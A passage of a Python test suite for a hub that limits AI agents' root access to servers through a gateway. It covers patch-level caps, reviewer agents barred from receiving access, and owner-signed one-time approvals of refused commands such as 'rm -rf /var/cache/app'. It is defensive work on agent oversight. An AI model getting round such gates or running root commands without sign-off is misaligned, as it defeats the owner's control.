                          view["credentials"]["cloudflare:new"]["agents"]), ([], ["studio"]))

    def test_door_fleet_names_the_agent_that_holds_the_fleet_s_own_servers(self):
        """The manager names the DevOps agent (door_fleet), and GET /ui/door gives the app the fleet's Linux servers,
        that name and the manager. The app decides: it takes a server and an agent only by what its own Tailscale and
        the servers themselves say. A rename and a removal follow, as for the door's other names."""
        team = self.origin_team()
        team["servers"] = {name: {"kind": "linux", "user": "fleet"} for name in ("vps", "lead-box")}
        self.write_team(team)
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual(view["fleet"], {"servers": {"hub": hub.TEAM["addresses"]["hub"], "lead-box": "127.0.0.9",
                                                     "vps": hub.TEAM["addresses"]["vps"]},
                                         "holder": None, "manager": None})      # the manager runs on the hub's server
        self.assertIn("door_fleet", [t["name"] for t in hub.tools_for("manager")])
        self.assertNotIn("door_fleet", [t["name"] for t in hub.tools_for("vps", ("vps", "T-1", "1"))])
        base = {"agent": "lead", "why": "the owner named it for the fleet's servers"}
        with self.no_door_round(hub.now() - 180):
            said = hub.t_door_fleet("manager", dict(base, request_id="fleet-test-1"))
            # until the Mac's round gives Lead the servers, the hub records no holder of them, and a blocked agent's
            # question sent the work to Lead with no word of that round, while the door refuses Lead's calls
            for line in (hub.access_route("studio", "server:vps", "manager", "patch"),
                         hub.grant_check("studio", "server:vps", "patch")):
                self.assertIn("Who holds the fleet's own servers changed with door_fleet", line)
                self.assertIn("and the hub records the holder then. " + hub.DOOR_EARLY_REFUSAL + " " +
                              hub.DOOR_EARLY_TASK, line)
            hub.DOOR_HELD["at"] = hub.now() + 1             # the Mac's word: the door's file holds a later view
            self.assertNotIn("changed with door_fleet", hub.access_route("studio", "server:vps", "manager", "patch"))
            hub.door_changes_sweep(hub.now())
            self.assertEqual(hub.door_changes(), {})        # so a hub that starts again reads nothing old as new
        self.assertIn("Lead holds the fleet's own servers through the door once the owner's app has put the door's "
                      "parts on them: fixed root forms and `ops <server> health`", said)
        # it invites a task at once, and the door takes Lead's calls only from the Mac's next round: the words say so,
        # with when that Mac's last round started (a Mac that runs no round shows), and the task says so to Lead
        self.assertIn("Give it the work on such a server with create_task. The door acts on this from the owner's "
                      "Mac's next door round after the change, usually within 10 minutes while the Mac's app runs "
                      "(its last door round started 3 minutes ago); until then it acts as before. " +
                      hub.DOOR_EARLY_REFUSAL + " " + hub.DOOR_EARLY_TASK, said)
        self.assertEqual(self.origin_team()["door"]["fleet"], "lead")
        self.assertEqual(hub.t_door_fleet("manager", dict(base, request_id="fleet-test-1")), said)      # one command
        self.assertIn("It was so already", hub.t_door_fleet("manager", dict(base, request_id="fleet-test-2")))
        # gate step 7 (reader D, 5 December 2026): a reviewer takes no access that an agent gives it, the fleet's own
        # servers neither, and the words of its need send the manager to no holder of them. The bug: the manager
        # names the reviewer, and the owner's app gives it every agent's server at its next round.
        for name in ("lead", "studio"):
            hub.TEAM["agents"][name]["reviewer"] = True
        with self.assertRaisesRegex(hub.ToolError, "^lead reviews the work of the team, so it takes no access that "
                                                   "an agent gives it: only the owner grants it one"):
            hub.t_door_fleet("manager", dict(base, request_id="fleet-test-3"))
        line = hub.access_route("studio", "server:vps", "manager", "patch")
        self.assertIn("studio reviews the work of the team, so it takes no access that an agent gives it, and "
                      "door_fleet does not name it: answer the question", line)
        self.assertNotIn("Give the work on vps", line)
        for name in ("lead", "studio"):
            del hub.TEAM["agents"][name]["reviewer"]
        self.assertNotIn("reviews the work of the team", hub.access_route("studio", "server:vps", "manager", "patch"))
        self.assertEqual(self.request("/ui/door?db=test-generation", source=OWNER)[1]["fleet"]["holder"], "lead")
        # the door knows a caller by its server's address: an agent on a Mac or beside another agent is refused
        for agent, why in (("studio", "runs on no Linux server of the fleet"), ("ghost", "no agent of this fleet")):
            with self.subTest(agent=agent), self.assertRaisesRegex(hub.ToolError, why):
                hub.t_door_fleet("manager", {"request_id": "fleet-test-9", "agent": agent, "why": "a test"})
        team = self.origin_team()
        team["agents"]["scout"] = {"role": "worker", "runtime": "codex", "machine": "vps", "can": ["shell"]}
        self.write_team(team)
        with self.assertRaisesRegex(hub.ToolError, "Vps shares vps with Scout: the door knows a caller by its "
                                                   "server's address"):
            hub.t_door_fleet("manager", {"request_id": "fleet-test-8", "agent": "vps", "why": "a test"})
        for bad in ({"agent": ""}, {"agent": "lead", "why": ""}):
            with self.subTest(bad=bad), self.assertRaises(hub.ToolError):
                hub.t_door_fleet("manager", dict({"request_id": "fleet-test-7", "why": "a test"}, **bad))
        # a rename and a removal
        team = self.origin_team()
        self.assertEqual(hub.renamed_team(team, "lead", "ops")["door"]["fleet"], "ops")
        gone = hub.removed_team(team, "lead")
        self.assertNotIn("fleet", gone["door"])
        hub.validate_team(gone)
        team["door"]["fleet"] = "nobody"
        with self.assertRaisesRegex(ValueError, "door.fleet names the agent that holds the fleet's own servers"):
            hub.validate_door(team)
        said = hub.t_door_fleet("manager", {"request_id": "fleet-test-3", "agent": "none", "why": "it left"})
        self.assertIn("No agent is named for the fleet's own servers now", said)
        self.assertIn("to you when you run alone on a server that is not the hub's", said)
        self.assertNotIn("fleet", self.origin_team()["door"])

    def test_an_agent_on_the_hub_s_server_holds_none_of_the_fleet_s_own_servers(self):
        """The door takes no caller at the hub's own address, and the owner's app gives such an agent nothing: so the
        hub names no manager that runs there, and door_fleet refuses an agent there with the reason."""
        self.assertEqual(hub.TEAM["agents"]["manager"]["machine"], "hub")
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertIsNone(view["fleet"]["manager"])
        with self.assertRaisesRegex(hub.ToolError, "Manager runs on the hub's server, and the door takes no caller at "
                                                   "the hub's own address"):
            hub.t_door_fleet("manager", {"request_id": "fleet-test-5", "agent": "manager", "why": "a test"})
        team = self.origin_team()
        team["addresses"]["manager-box"] = "127.0.0.31"
        team["servers"] = {"manager-box": {"kind": "linux", "user": "fleet"}}
        team["agents"]["manager"]["machine"] = "manager-box"
        self.write_team(team)
        self.assertEqual(self.request("/ui/door?db=test-generation", source=OWNER)[1]["fleet"]["manager"], "manager")
        self.assertIn("Manager holds the fleet's own servers", hub.t_door_fleet(
            "manager", {"request_id": "fleet-test-6", "agent": "manager", "why": "the fleet has no DevOps agent"}))

    def test_a_blocked_agent_that_names_one_of_the_fleet_s_own_servers_gets_its_holder_and_no_step_for_the_owner(self):
        """In a fleet with a door. Each reader gets its own line: the manager the tool that names the holder, a lead
        the way up, and the holder that asks for more than patch the fact that no agent gets more there."""
        team = self.origin_team()
        team["servers"] = {"vps": {"kind": "linux", "user": "fleet"}}
        self.write_team(team)
        self.assertTrue(hub.fleet_server("vps"))
        line = hub.access_route("studio", "server:vps", "manager", "fix")
        self.assertIn("vps is one of the fleet's own servers, which the owner's app gives to one agent, all together, "
                      "at patch: the agent that you name with door_fleet", line)
        self.assertIn("raise no Needs-you item that asks the owner for a root command", line)
        self.assertNotIn("say what the work needs it for", line)
        self.assertIn("the agent that you name with door_fleet", hub.access_route("studio", "server:vps", "manager"))
        said = hub.access_route("studio", "server:vps", "lead", "fix", restarts="manager")      # a lead reads it
        self.assertIn("It is one of the fleet's own servers, which no agent holds yet: the manager names the agent "
                      "that holds them. Pass the question up with answer(..., pass_up=true).", said)
        self.assertNotIn("you name", said)
        self.assertNotIn("The manager cannot settle it either", said)
        self.assertEqual(self.grant(agent="lead", server="vps", level="patch")[0], 200)
        line = hub.access_route("studio", "server:vps", "manager", "fix")
        self.assertIn("Held now by lead (patch): lead can do this part of the work", line)
        self.assertIn("give that part to lead with create_task", line)
        self.assertNotIn("door_fleet", line)
        # the holder itself, after the door refused a command of its own there
        own = hub.access_route("lead", "server:vps", "manager", "fix")
        self.assertIn("at patch only, which does not reach fix", own)
        self.assertIn("patch is the most that any agent gets on a machine of the fleet: the fixed root forms, and no "
                      "command, file or script of its own. If the work cannot be done with them, raise a Needs-you "
                      "item that says what the server needs and why.", own)
        self.assertNotIn("Give the work on vps to that agent", own)
        self.assertIn("at patch already", hub.access_route("lead", "server:vps", "manager", "patch"))
        # the manager's own grant tool says the same as the route
        self.assertIn("the agent that you name with door_fleet", hub.grant_check("studio", "server:vps", "patch"))
        # door_fleet moves them to Vps: Lead stays in the record until the Mac's round, and the line that gave Lead the
        # work said nothing of the move, which the door makes at that round, maybe in the middle of that task
        with self.no_door_round():
            hub.t_door_fleet("manager", {"request_id": "fleet-test-10", "agent": "vps", "why": "a test"})
            line = hub.access_route("studio", "server:vps", "manager", "fix")
        self.assertIn("Held now by lead (patch)", line)
        self.assertIn("Who holds the fleet's own servers changed with door_fleet", line)

    def test_door_fleet_needs_a_door(self):
        team = self.origin_team()
        del team["door"]
        team["servers"] = {"lead-box": {"kind": "linux", "user": "fleet"}}
        self.write_team(team)
        with self.assertRaisesRegex(hub.ToolError, "This fleet has no door"):
            hub.t_door_fleet("manager", {"request_id": "fleet-test-4", "agent": "lead", "why": "a test"})

    def test_a_deleted_agent_leaves_the_door_s_lists(self):
        """removed_team left the agent's name in the door's lists of agents, so validate_door refused the delete of
        any agent with a key of the door or a GitOps target (400). Its name leaves them: a key that only it used
        stays with the door for nobody, and a GitOps target that only it had ends."""
        self.grant(level="fix")
        self.grant(agent="studio", server="web-2", level="fix")
        self.door_key(users=["studio", "vps"])
        team = self.origin_team()
        team["door"]["credentials"]["cloudflare:two"] = {"secret": self.ref, "agents": ["vps"]}
        team["door"]["gitops"] = {"acme/gitops": {"sync": "s.yml", "agents": ["vps"]},
                                  "acme/both": {"sync": "s.yml", "agents": ["studio", "vps"]}}
        hub.validate_door(team)
        gone = hub.removed_team(team, "vps")
        hub.validate_team(gone)
        self.assertEqual(gone["door"]["credentials"], {"cloudflare:acme": {"secret": self.ref, "agents": ["studio"]},
                                                       "cloudflare:two": {"secret": self.ref}})
        self.assertEqual(gone["door"]["gitops"], {"acme/both": {"sync": "s.yml", "agents": ["studio"]}})
        self.assertNotIn("gitops", hub.removed_team(gone, "studio")["door"])
        self.assertEqual(team["door"]["gitops"]["acme/gitops"]["agents"], ["vps"])     # the caller's copy is whole

    def test_a_door_key_needs_no_env(self):
        """The coordinator, 7 November 2026: the manager's and an agent's first request for a door key were both
        refused for want of env, which no agent reads. The hub names the key in the vault after its door name. A name
        that the request gives and that breaks a rule gets that rule (F18), never the words for a name that is too
        long, which are about the hub's own name. A setting whose name starts with the app's own name does not repeat
        it (the supervisor's finding of 26 November 2026: DOOR_APP_ACME_CRM_ACME_CRM_REPORT_READ_KEY on the owner's
        screen)."""
        for door, env in (("Cloudflare:Acme", "DOOR_CLOUDFLARE_ACME_KEY"),
                          ("app:shop:STRIPE_SECRET_KEY", "DOOR_APP_SHOP_STRIPE_SECRET_KEY"),
                          ("app:acme-crm:ACME_CRM_REPORT_READ_KEY", "DOOR_APP_ACME_CRM_REPORT_READ_KEY"),
                          ("app:shop:SHOPIFY_TOKEN", "DOOR_APP_SHOP_SHOPIFY_TOKEN")):
            with self.subTest(door=door):
                hub.t_request_secret("manager", {"kind": "api_key", "door": door, "why": "a test", "details": STEPS})
                nid = hub.q1("SELECT max(id) AS id FROM needs WHERE kind='secret'")["id"]
                self.assertEqual(hub.need_secret(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))["env"], env)
        # Two settings never share one name: app:shop:SHOP_TOKEN takes DOOR_APP_SHOP_TOKEN, so app:shop:TOKEN, whose
        # only name that is, must give env; app:crm:X_KEY holds DOOR_APP_CRM_X_KEY, so app:crm:CRM_X_KEY takes the whole
        # name; a request again of an open card's door name joins that card (the Door area's readers). Bug: the second
        # setting joins the first one's card, or gets "nothing to type" for the other's key.
        hub.q("DELETE FROM needs WHERE kind='secret'")      # one asker waits for five cards at most
        for door, env in (("app:shop:SHOP_TOKEN", "DOOR_APP_SHOP_TOKEN"), ("app:crm:X_KEY", "DOOR_APP_CRM_X_KEY"),
                          ("app:crm:CRM_X_KEY", "DOOR_APP_CRM_CRM_X_KEY")):
            with self.subTest(door=door):
                hub.t_request_secret("manager", {"kind": "api_key", "door": door, "why": "a test", "details": STEPS})
                nid = hub.q1("SELECT max(id) AS id FROM needs WHERE kind='secret'")["id"]
                self.assertEqual(hub.need_secret(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))["env"], env)
        self.assertEqual(hub.door_request_env("app:crm:CRM_X_KEY"), "DOOR_APP_CRM_CRM_X_KEY")    # its open card's name
        with self.assertRaisesRegex(hub.ToolError, "already has the vault's name for app:shop:TOKEN: give env"):
            hub.t_request_secret("manager", {"kind": "api_key", "door": "app:shop:TOKEN", "why": "a test",
                                             "details": STEPS})
        # an open card of the old long name keeps its name for a request again (the card that the owner saw), and a
        # key of the catalog holds its name as an open card does
        hub.q("DELETE FROM needs WHERE kind='secret'")
        hub.t_request_secret("manager", {"kind": "api_key", "door": "app:crm:CRM_Y_KEY", "env": "DOOR_APP_CRM_CRM_Y_KEY",
                                         "why": "a test", "details": STEPS})
        self.assertEqual(hub.door_request_env("app:crm:CRM_Y_KEY"), "DOOR_APP_CRM_CRM_Y_KEY")
        hub.q("DELETE FROM needs WHERE kind='secret'")
        held = "bws://0000aaaa-0000-4000-8000-000000000077"
        hub.TEAM.setdefault("logins", {})[held] = {"title": "DOOR_APP_SHOP_TOKEN", "kind": "api_key",
                                                    "env": "DOOR_APP_SHOP_TOKEN"}
        self.addCleanup(hub.TEAM["logins"].pop, held, None)
        with self.assertRaisesRegex(hub.ToolError, "already has the vault's name for app:shop:TOKEN: give env"):
            hub.t_request_secret("manager", {"kind": "api_key", "door": "app:shop:TOKEN", "why": "a test",
                                             "details": STEPS})
        with self.assertRaisesRegex(hub.ToolError, "give env, a shorter name"):
            hub.t_request_secret("manager", {"kind": "api_key", "door": "app:shop:" + "A" * 60 + "_KEY",
                                             "why": "a test"})
        with self.assertRaisesRegex(hub.ToolError, "CLOUDFLARE_AUTHKEY does not end as an API key's name does: .* for "
                                                   "example CLOUDFLARE_AUTH_KEY"):
            hub.t_request_secret("manager", {"kind": "api_key", "door": "cloudflare:two", "env": "CLOUDFLARE_AUTHKEY",
                                             "why": "a test", "details": STEPS})

    def test_nobody_can_ask_for_a_model_key_for_the_door(self):
        """The owner, 11 November 2026: "no, I dont want any api key! it needs to be the agent itself". The door calls
        no model, so model is no name of its rules: request_secret refuses it, for the manager and for a worker, and
        so does team.json."""
        for agent in ("manager", "vps"):
            with self.subTest(agent=agent), self.assertRaisesRegex(hub.ToolError, "door is the key's name"):
                hub.t_request_secret(agent, {"kind": "api_key", "door": "model", "why": "a test",
                                             "task_id": "T-1"})
            # nor for an Azure account, which needs a tenant and a client id beside its key, that no card gives: a card
            # for it would ask the owner for a key that the door cannot use (a Fable read of 22 November 2026)
            with self.subTest(agent=agent, door="azure"), \
                    self.assertRaisesRegex(hub.ToolError, "Ask for no key of azure:one: an azure account of the door"):
                hub.t_request_secret(agent, {"kind": "api_key", "door": "azure:one", "why": "a test",
                                             "task_id": "T-1"})
        self.assertIsNone(hub.q1("SELECT id FROM needs WHERE kind='secret'"))
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        team = json.loads(json.dumps(self.origin_team()))
        team["door"]["credentials"] = {"model": {"secret": self.ref}}
        with self.assertRaisesRegex(ValueError, "'model' is not <provider>:<account>"):
            hub.validate_door(team)

    def test_the_door_reads_the_release_that_the_hub_runs(self):
        """DevOps plan 13, item 2: GET /door/release carries the hub's signed manifest, and only to the door's address;
        the door checks it with its own pinned keys."""
        manifest = {"version": "2026.11.9", "revision": "cd" * 20, "signature": "c2ln"}
        (self.kit / "release.json").write_text(json.dumps(manifest))
        self.assertEqual(self.request("/door/release", source=OWNER)[0], 403)
        self.assertEqual(self.request("/door/release", source=DOOR), (200, manifest))
        (self.kit / "release.json").unlink()
        self.assertEqual(self.request("/door/release", source=DOOR)[0], 404)

    def test_a_sealed_copy_waits_for_the_door_s_own_address(self):
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        armor = base64.b64encode(b"age-encryption.org/v1\n-> X25519 abc\nxyz\n--- mac\nbody").decode()
        sealed = ("-----BEGIN AGE ENCRYPTED FILE-----\n" +
                  "".join(armor[i:i + 64] + "\n" for i in range(0, len(armor), 64)) +
                  "-----END AGE ENCRYPTED FILE-----\n")
        copy = hub.door_deliver(self.ref, sealed)
        self.assertEqual(self.request("/door/sealed", source=OWNER)[0], 403)
        status, answer = self.request("/door/sealed", source=DOOR)
        self.assertEqual((status, answer["copies"]), (200, [{"id": copy, "login": self.ref, "sealed": sealed}]))
        self.assertEqual(self.request(f"/door/sealed/{copy}", {"sha256": "a" * 64}, source=OWNER)[0], 403)
        status, answer = self.request(f"/door/sealed/{copy}", {"sha256": "a" * 64}, source=DOOR)
        self.assertEqual((status, answer), (200, {"id": copy, "fetched": True}))
        self.assertEqual(self.request("/door/sealed", source=DOOR)[1]["copies"], [])
        row = hub.q1("SELECT sealed, sha256 FROM door_copies WHERE id=?", (copy,))
        self.assertEqual((row["sealed"], row["sha256"]), ("", "a" * 64))
        with self.assertRaises(hub.Refusal):
            hub.door_deliver("bws://00000002-0000-4000-8000-000000000000", sealed)
        # R06: the door asks for a new copy of a value that it kept from before the central vault signed each key's
        # kind: its fetched copy goes, so the next pass seals it again; a reference that the door does not hold, or a
        # list of another shape, changes nothing, and only the door's address asks
        other = "bws://00000002-0000-4000-8000-000000000000"
        self.assertEqual(self.request("/door/sealed/fresh", {"logins": [self.ref]}, source=OWNER)[0], 403)
        self.assertEqual(self.request("/door/sealed/fresh", {"logins": self.ref}, source=DOOR)[0], 400)
        self.assertEqual(self.request("/door/sealed/fresh", {"logins": [other]}, source=DOOR), (200, {"fresh": 0}))
        self.assertTrue(hub.q1("SELECT 1 FROM door_copies WHERE id=?", (copy,)))
        self.assertEqual(self.request("/door/sealed/fresh", {"logins": [self.ref.upper()]}, source=DOOR),
                         (200, {"fresh": 1}))
        self.assertIsNone(hub.q1("SELECT 1 FROM door_copies WHERE login=?", (self.ref,)))

    def door_calls(self):
        """The door's six routes, each as (path, body), with what they read and write: a signed release, a copy that
        waits for the door (its id is in one path) and one that the door opened."""
        (self.kit / "release.json").write_text(json.dumps({"version": "2026.12.1"}))
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        waiting = hub.ins("INSERT INTO door_copies(login,sealed,created) VALUES(?,?,?)",
                          (self.ref, "a sealed copy", hub.now()))
        hub.ins("INSERT INTO door_copies(login,sealed,created,fetched,sha256) VALUES(?,'',?,?,?)",
                (self.ref, hub.now(), hub.now(), "b" * 64))
        return (("/door/sealed", None), ("/door/release", None), ("/door/peer-policy", None), ("/door/approvals", None),
                (f"/door/sealed/{waiting}", {"sha256": "a" * 64}), ("/door/sealed/fresh", {"logins": [self.ref]}))

    def test_the_door_s_routes_are_no_routes_of_a_cloud_hub(self):
        """The door's six routes know their caller by its address alone. On a cloud hub no address alone is anybody
        (Cloud A1a), and a cloud hub has no door: each of the six answers 404 there, also to the address that team.json
        names as the door's, and the door's copies and the time of its last read stay as they were."""
        calls = self.door_calls()

        def held():
            return [tuple(row) for row in hub.q("SELECT * FROM door_copies ORDER BY id")], hub.DOOR["approvals_at"]
        with patch.dict(hub.DOOR, approvals_at=1.0), patch.dict(hub.CFG, cloud_mode=True):
            before = held()
            for path, body in calls:
                for spelled in (path, path.replace("/door", "/%64oor")):
                    with self.subTest(path=spelled):
                        self.assertEqual(self.request(spelled, body, source=DOOR), (404, {"error": "not found"}))
                        self.assertEqual(held(), before)

    def test_a_hub_of_one_s_own_answers_each_door_route_to_its_door_alone(self):
        """What a cloud hub does not have (the test before this one) stays as it was on a hub of one's own."""
        with patch.dict(hub.DOOR, approvals_at=1.0):
            for path, body in self.door_calls():
                with self.subTest(path=path):
                    self.assertEqual(self.request(path, body, source=OWNER)[0], 403)
                    self.assertEqual(self.request(path, body, source=DOOR)[0], 200)
            self.assertGreater(hub.DOOR["approvals_at"], 1.0)
        self.assertEqual(hub.q("SELECT * FROM door_copies"), [], "it opened the waiting one and asked for new ones")

    def test_the_owners_signed_yes_to_a_door_call_reaches_only_the_door(self):
        """DevOps plan 5.4 (D11, D22): the manager names the call hash that the door refused; the app signs the
        owner's yes to it, the hub keeps it with his answer, and only the door's address reads it."""
        call = refusal("c" * 64)
        said = hub.t_raise_needs_you("manager", {"title": "Start the release runner", "why": "It adds cost",
                                                 "what_to_do": "Answer yes, and the door runs ops aws:acme call ec2 "
                                                               "RunInstances once", "door_call": call,
                                                 "options": ["Yes, run it once", "No"]})
        self.assertIn("lets that exact call through once", said)
        nid = int(said.split("N-")[1].split(".")[0])
        item = hub.need_view(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))
        self.assertEqual(item["door_call"], call)
        self.assertNotIn("approval", item)
        fleet, at = hub.fleet_id(), round(hub.now())

        def door_call(**more):
            return json.dumps(dict({"v": 1, "kind": "door-call", "fleet": fleet, "need": nid, "call": call, "at": at},
                                   **more), sort_keys=True, separators=(",", ":"))
        yes = door_call()
        # and what the door would refuse (door.approval), which would close the item with no yes at the door (a
        # review of 20 November 2026: a Mac whose clock is six minutes fast)
        for wrong, choice, why in ((yes.replace(call, "d" * 64), 0, "this item's door call"),
                                   (yes + " ", 0, "canonical form"), (yes, 1, "only the first option"),
                                   (door_call(fleet="another-fleet"), 0, "not of this fleet"),
                                   (door_call(at=at + 360), 0, "in the future by the hub's clock"),
                                   (door_call(at=at - hub.DOOR_APPROVAL_DAYS * 86400 - 60), 0, "older than the door"),
                                   (door_call(v=True), 0, "canonical form"), (door_call(need=float(nid)), 0,
                                                                              "canonical form"),
                                   (door_call(at=float(at)), 0, "canonical form")):
            status, answer = self.owner(f"/ui/needs/{nid}", choice=choice, statement=wrong, signature="c2ln")
            self.assertEqual(status, 400, answer)
            self.assertIn(why, answer["error"])
        status, answer = self.owner(f"/ui/needs/{nid}", choice=0)
        self.assertEqual(status, 409, answer)
        self.assertIn("owner key on the Mac", answer["error"])
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"])
        status, answer = self.owner(f"/ui/needs/{nid}", choice=0, statement=yes, signature="c2ln")
        self.assertEqual(status, 200, answer)
        self.assertEqual(self.request("/door/approvals", source=OWNER)[0], 403)
        status, answer = self.request("/door/approvals", source=DOOR)
        self.assertEqual((status, answer["approvals"]), (200, [{"need": nid, "statement": yes, "signature": "c2ln"}]))
        plain = hub.t_raise_needs_you("manager", {"title": "Which name", "why": "The owner names it",
                                                  "what_to_do": "Answer with a name", "reason": "person"})
        status, answer = self.owner(f"/ui/needs/{int(plain.split('N-')[1].split('.')[0])}", answer="Yes",
                                    statement=yes, signature="c2ln")
        self.assertEqual((status, answer.get("error")), (400, "this Needs-you item names no door call"))
        for bad in ({"door_call": "not a hash", "options": ["Yes", "No"]}, {"door_call": call}):
            with self.assertRaises(hub.ToolError):
                hub.t_raise_needs_you("manager", dict({"title": "Start it", "why": "It adds cost",
                                                       "what_to_do": "Say yes"}, **bad))

    def test_the_task_of_a_door_card_hears_run_it_once_and_no(self):
        """A review of 20 November 2026 (T-1566): the owner's press on the door's card reached only the manager, which
        raised it, and the task that the card is for asked every two hours. His Run it once, his No and his words
        reach that task in the same write now, with no quiet mark, on the app and on the hub's own board, also for a
        card of a call that is no run; the manager reads that the hub told it and which question of that task still
        waits; Full access stays the door's own news; a card whose question is that task's own answers it once; an
        ended task hears nothing; and a No takes nothing from another card's yes."""
        self.grant(agent="vps", server="web-1", level="fix")

        def card(script, task=None, **more):
            task = task or hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Rotate the logs','vps','working')")
            fields = run_card(script=script, **more)
            hub.q("UPDATE door_record SET task=? WHERE call=?", (f"T-{task}", fields["door_call"]))
            nid = int(hub.t_raise_needs_you("manager", fields).split("N-")[1].split(".")[0])
            return task, nid, fields["door_call"], hub.need_title(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))

        def said(agent, task=None):
            return [r["text"] for r in hub.q("SELECT text FROM events WHERE agent=? AND kind='say' AND "
                                             "(? IS NULL OR task=?) ORDER BY id", (agent, task, task))]

        def question(task):
            return hub.ins("INSERT INTO questions(task,asker,requester,text,asked) VALUES(?,'vps','manager',"
                           "'Has the owner answered?',?)", (task, hub.now()))

        def run_once(nid, call):
            yes = json.dumps({"v": 1, "kind": "door-call", "fleet": hub.fleet_id(), "need": nid, "call": call,
                              "at": round(hub.now())}, sort_keys=True, separators=(",", ":"))
            self.assertEqual(self.owner(f"/ui/needs/{nid}", choice=0, statement=yes, signature="c2ln")[0], 200)
        once, nid, call, title = card("logrotate -f /etc/logrotate.conf\n")
        asked = question(once)
        run_once(nid, call)
        first = nid
        self.assertEqual(said("vps", once), [
            f"[hub] The owner pressed \"Run it once\" on N-{nid} ({title}): the door lets that call through one time. "
            f"Send the same script again, character for character, and go on with the task; a call that already ran "
            f"needs nothing more. If the door refuses it again, send it once more after one minute, and if it still "
            f"refuses it, send it no more and give your requester the door's own words."])
        self.assertEqual(hub.q1("SELECT extra FROM events WHERE task=? AND kind='say'", (once,))["extra"], "{}")
        self.assertIn(f"The hub gave T-{once}, the task that the card is for, this answer and what the door does now: "
                      f"do not pass it on again. Its question Q-{asked} still waits: answer it too, because this "
                      f"answer closes no question of T-{once}.", said("manager")[-1])
        # a second card of the same call, answered No: that call keeps the first card's yes, and the manager reads why
        _, again, _, _ = card("logrotate -f /etc/logrotate.conf\n", task=once)
        self.assertEqual(self.owner(f"/ui/needs/{again}", choice=2)[0], 200)
        self.assertEqual(len(said("vps", once)), 1)
        self.assertIn(f"The hub told T-{once} nothing: the owner's signed answer to that call on N-{first} stands.",
                      said("manager")[-1])
        no, nid, _, title = card("journalctl --vacuum-time=7d\n")
        self.assertEqual(self.owner(f"/ui/needs/{nid}", choice=2)[0], 200)
        refused = (f"[hub] The owner answered N-{{}} ({{}}): \"No\". This answer gives that call no yes: do not send it "
                   f"again, and do not do its work another way. Ask your requester what to do instead, unless your "
                   f"question about it is still open.")
        self.assertEqual(said("vps", no), [refused.format(nid, title)])
        # the same No on the hub's own board
        board, nid, _, title = card("journalctl --vacuum-size=1G\n")
        status, _ = self.request(f"/needs/{nid}", {"choice": "2"}, source=OWNER,
                                 headers={"Content-Type": "application/json", "Accept": "application/json"})
        self.assertIn(status, (200, 303))
        self.assertEqual(said("vps", board), [refused.format(nid, title)])
        words, nid, _, title = card("du -sh /srv\n")
        self.assertEqual(self.owner(f"/ui/needs/{nid}", answer="Why root?")[0], 200)
        self.assertEqual(said("vps", words), [f"[hub] The owner answered N-{nid} ({title}) in words, which give the "
                                              f"door no yes: \"Why root?\". manager, which raised the card, tells you "
                                              f"what comes next: do not end the task for this, and do not send that "
                                              f"call again until it does."])
        self.assertIn("these words and told it to wait for you: tell it what comes next.", said("manager")[-1])
        # Full access: nothing here, because the task hears it when the door has it (door_mode_news)
        full, nid, _, _ = card("ls /var/log\n")
        waits = question(full)
        mode = json.dumps({"v": 1, "kind": "door-mode", "fleet": hub.fleet_id(), "host": "web-1", "mode": "full",
                           "at": int(time.time())}, sort_keys=True, separators=(",", ":"))
        status, answer = self.owner(f"/ui/needs/{nid}", choice=1, statement=mode, signature="c2ln")
        self.assertEqual(status, 200, answer)
        self.assertEqual(said("vps", full), [])
        self.assertIn(f"The door tells T-{full} when it has Full access on web-1: do not pass it on. Its question "
                      f"Q-{waits} still waits", said("manager")[-1])
        # a card of a call that is no run tells its task too, and takes one answer
        delete = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Delete the July copies','vps','working')")
        call = refusal("e" * 64, "aws:acme", "delete")
        hub.q("UPDATE door_record SET task=? WHERE call=?", (f"T-{delete}", call))
        fields = {"title": "Delete the July copies?", "why": "They fill the disk", "door_call": call,
                  "what_to_do": "Answer yes, and the door lets ops aws:acme delete through once",
                  "options": ["Yes, delete them once", "No"]}
        with self.assertRaises(hub.ToolError):
            hub.t_raise_needs_you("manager", dict(fields, multi=True))
        nid = int(hub.t_raise_needs_you("manager", fields).split("N-")[1].split(".")[0])
        run_once(nid, call)
        self.assertTrue(said("vps", delete)[0].startswith(
            f"[hub] The owner pressed \"Yes, delete them once\" on N-{nid} (Delete the July copies?): the door lets "
            f"that call through one time. Send the same call again, character for character"), said("vps", delete))
        # an ended task hears nothing, and a card whose question is the task's own answers that question once
        ended, nid, _, _ = card("ls /etc\n")
        hub.q("UPDATE tasks SET state='canceled' WHERE id=?", (ended,))
        self.assertEqual(self.owner(f"/ui/needs/{nid}", choice=2)[0], 200)
        self.assertEqual(said("vps", ended), [])
        own = hub.ins("INSERT INTO tasks(title,owner,state,requester) VALUES('Clean the cache','vps','input-required',"
                      "'manager')")
        mine = question(own)
        hub.q("UPDATE tasks SET waiting_on=? WHERE id=?", (f"Q-{mine}", own))
        _, nid, _, _ = card("rm -rf /var/cache/app\n", task=own, question_id=f"Q-{mine}")
        self.assertEqual(self.owner(f"/ui/needs/{nid}", choice=2)[0], 200)
        self.assertEqual(len(said("vps", own)), 1)                  # the answer of its question, once
        self.assertNotIn("the task that the card is for", said("manager")[-1])

    def test_one_job_on_one_server_is_one_door_card(self):
        """The owner, 21 November 2026, of six cards that read the same, the six parts of one root script of 13,152
        characters for one task on one server: "every time the same?", and "One part at a time". One open card for
        one job, whose next card comes after his answer (this test held the interim rule of one part at a time
        before, in place). Bug: the manager raises the parts of one job as several open cards, or one call twice,
        and he presses six times for one job."""
        self.grant(agent="vps", server="web-1", level="fix")
        self.grant(agent="vps", server="web-2", level="fix")
        setup = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Set up the acme worker','vps','working')")
        logs = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Rotate the acme logs','vps','working')")

        def card(script, task=setup, **more):
            """A run's card; its line of the door's record names the task, or none."""
